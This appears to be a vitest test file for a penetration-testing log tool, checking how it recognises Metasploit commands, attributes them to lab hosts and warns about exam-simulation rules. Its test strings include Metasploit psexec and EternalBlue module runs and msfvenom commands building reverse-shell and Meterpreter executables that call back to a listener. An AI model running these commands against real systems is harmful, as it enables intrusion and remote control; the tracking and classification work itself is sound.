import { describe, it, expect } from 'vitest';
import type { Engagement } from '../../../types/engagement';
import type { Host } from '../../../types/host';
import type { LogEntry } from '../../../types/log';
import { isMetasploitLine, metasploitHostIds, metasploitWarning } from '../../../engines/checklist';
import { msfModules } from '../../../engines/report/tools';

describe('isMetasploitLine rules', () => {
  it('short-form multi handler is not metasploit', () => {
    expect(isMetasploitLine('use multi/handler')).toBe(false);
    expect(isMetasploitLine('msf6 > use exploit/multi/handler')).toBe(false);
  });
  it('resource file without a module is not metasploit', () => {
    expect(isMetasploitLine('msfconsole')).toBe(false);
    expect(isMetasploitLine('msfconsole -q')).toBe(false);
    expect(isMetasploitLine('msfconsole -r handler.rc')).toBe(false);
    expect(isMetasploitLine('search ms17')).toBe(false);
  });
  it('prompt-prefixed use exploit counts', () => {
    expect(isMetasploitLine('msf6 > use exploit/windows/smb/psexec')).toBe(true);
    expect(isMetasploitLine('msf6 exploit(windows/smb/psexec) > use auxiliary/scanner/smb/smb_version')).toBe(true);
  });
  it('short-form exploit path counts', () => {
    expect(isMetasploitLine('use windows/smb/psexec')).toBe(true);
    expect(isMetasploitLine('msfconsole -x "use windows/smb/psexec; run"')).toBe(true);
  });
});

describe('isMetasploitLine on a chained line (RAV-374)', () => {
  const msf = 'msfconsole -x "use exploit/windows/smb/psexec; run"';
  it('sees Metasploit behind housekeeping or another command', () => {
    expect(isMetasploitLine(`cd x && ${msf}`)).toBe(true);
    expect(isMetasploitLine(`nmap -p 445 10.0.0.5 && ${msf}`)).toBe(true);
    expect(isMetasploitLine(`nmap -p 445 10.0.0.5; ${msf}`)).toBe(true);
  });
  it('still ignores a handler or msfvenom behind another command', () => {
    expect(isMetasploitLine('cd x && msfconsole -q -x "use exploit/multi/handler; run"')).toBe(false);
    expect(isMetasploitLine('nmap -p 445 10.0.0.5 && msfvenom -p windows/x64/shell_reverse_tcp -f exe')).toBe(false);
    expect(isMetasploitLine('echo use exploit/windows/smb/psexec')).toBe(false);
  });
});

describe('isMetasploitLine', () => {
  it('flags msfconsole and module use', () => {
    expect(isMetasploitLine('sudo msfconsole -x "use exploit/windows/smb/ms17_010_eternalblue"')).toBe(true);
    expect(isMetasploitLine('use exploit/windows/smb/psexec')).toBe(true);
    expect(isMetasploitLine('use auxiliary/scanner/smb/smb_version')).toBe(true);
    expect(isMetasploitLine('use post/multi/manage/autoroute')).toBe(true);
  });

  it('multi/handler and msfvenom are never metasploit lines', () => {
    expect(isMetasploitLine('use exploit/multi/handler')).toBe(false);
    expect(isMetasploitLine('msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/shell_reverse_tcp; run"')).toBe(false);
    expect(isMetasploitLine('msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.0.1 -f exe')).toBe(false);
    expect(isMetasploitLine('nmap -p 445 10.0.0.5')).toBe(false);
  });
});

const engagement = (over: Partial<Engagement> = {}): Engagement => ({
  id: 'lab', name: 'Acme', kind: 'exam-sim', client: null, subLabel: null, scopeCidrs: [], domain: null, startsAt: null,
  endsAt: null, timeboxStart: null, timeboxMinutes: null, status: 'active', createdAt: 0, updatedAt: 0,
  lastActivityAt: null, lastRanOn: null, msfHostId: null, timeboxPausedMs: 0, timeboxPausedAt: null, captureOn: true, clearTerminalOnLock: false, ...over,
});
const host = (id: string, name: string, ip: string): Host => ({
  id, engagementId: 'lab', name, ip, os: 'windows', boardColumn: 'information-gathering', boardManual: false, access: 'none',
  createdAt: 0, updatedAt: 0, dualHomed: false, boardDerived: null, accessReviewedAt: null, adSet: null, adSetEffective: false,
});
const ms01 = host('ms01', 'MS01', '10.0.0.5');
const ms02 = host('ms02', 'MS02', '10.0.0.6');
const entry = (command: string, over: Partial<LogEntry> = {}): LogEntry => ({
  id: 'e', engagementId: 'lab', kind: 'command', title: 't', titleEdited: false, ranOn: 'Kali', hostIds: [],
  observations: null, returnedNothing: false, private: false, content: { kind: 'command', blocks: [{ command, output: '' }] },
  at: 1, createdAt: 1, updatedAt: 1, ...over,
});

describe('metasploit attribution and warning', () => {
  it('attributes the hosts a metasploit block names, and nothing for other lines', () => {
    expect(metasploitHostIds(entry('use exploit/windows/smb/psexec\nset RHOSTS 10.0.0.5'), engagement(), [ms01, ms02])).toEqual(['ms01']);
    expect(metasploitHostIds(entry('nmap 10.0.0.5'), engagement(), [ms01, ms02])).toEqual([]);
  });

  it('counts the entry host tags as well when a line leaves a variable for its shell (RAV-377)', () => {
    const line = 'msfconsole -x "use exploit/windows/smb/psexec; set RHOSTS 10.0.0.5 $IP"';
    expect(metasploitHostIds(entry(line, { hostIds: ['ms01', 'ms02'] }), engagement(), [ms01, ms02]).sort()).toEqual(['ms01', 'ms02']);
  });

  it('a chained line counts for the host its Metasploit segment names, not the one before it (RAV-374)', () => {
    const line = 'nmap -p 445 10.0.0.5 && msfconsole -x "use exploit/windows/smb/psexec; set RHOSTS 10.0.0.6; run"';
    expect(metasploitHostIds(entry(line), engagement(), [ms01, ms02])).toEqual(['ms02']);
    expect(metasploitHostIds(entry(`cd x && ${line.split(' && ')[1]}`), engagement(), [ms01, ms02])).toEqual(['ms02']);
    expect(msfModules([entry(line)], engagement(), [ms01, ms02])).toEqual([{ hostId: 'ms02', module: 'exploit/windows/smb/psexec' }]);
  });

  it('falls back to the entry host tags when no line names a host', () => {
    expect(metasploitHostIds(entry('use exploit/windows/smb/psexec', { hostIds: ['ms02', 'gone'] }), engagement(), [ms01, ms02])).toEqual(['ms02']);
  });

  it('meterpreter portfwd to another host does not warn', () => {
    const locked = engagement({ msfHostId: 'ms01' });
    const e = entry('', {
      content: { kind: 'command', blocks: [{ command: 'portfwd add -l 8080 -p 80 -r 10.0.0.6', output: '', shell: 'meterpreter MS01' }] },
    });
    const ids = metasploitHostIds(e, locked, [ms01, ms02]);
    expect(ids).toEqual(['ms01']);
    expect(metasploitWarning(e, locked, ids)).toBeNull();
  });

  it('warns only for another host than the locked one', () => {
    const locked = engagement({ msfHostId: 'ms01' });
    const e = entry('msfconsole -x "use exploit/windows/smb/psexec"');
    expect(metasploitWarning(e, locked, ['ms02'])).toMatch(/Metasploit/);
    expect(metasploitWarning(e, locked, ['ms01'])).toBeNull();
    expect(metasploitWarning(e, engagement(), ['ms02'])).toBeNull();
  });

  it('a logged Meterpreter payload counts for the target it was logged against, not the Kali it ran on', () => {
    const met = entry('msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.0.2.10 LPORT=443 -f exe -o met.exe',
      { payloadId: 'msf-win-x64-met-staged', ranOn: 'Kali', hostIds: ['ms02', 'gone'] });
    expect(metasploitHostIds(met, engagement(), [ms01, ms02])).toEqual(['ms02']);
    expect(metasploitWarning(met, engagement({ msfHostId: 'ms01' }), ['ms02'])).toMatch(/Metasploit/);
  });

  it('a logged non-Meterpreter payload is not Metasploit use', () => {
    const shell = entry('msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.0.2.10 LPORT=443 -f exe -o rev.exe',
      { payloadId: 'msf-win-x64-exe', hostIds: ['ms02'] });
    expect(metasploitHostIds(shell, engagement(), [ms01, ms02])).toEqual([]);
    expect(isMetasploitLine('msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.0.2.10 -f exe')).toBe(false);
  });

  it('no warning outside exam sims', () => {
    const e = entry('msfconsole -x "use exploit/windows/smb/psexec"');
    for (const kind of ['lab', 'client'] as const) {
      expect(metasploitWarning(e, engagement({ kind, msfHostId: 'ms01' }), ['ms02'])).toBeNull();
    }
  });
});
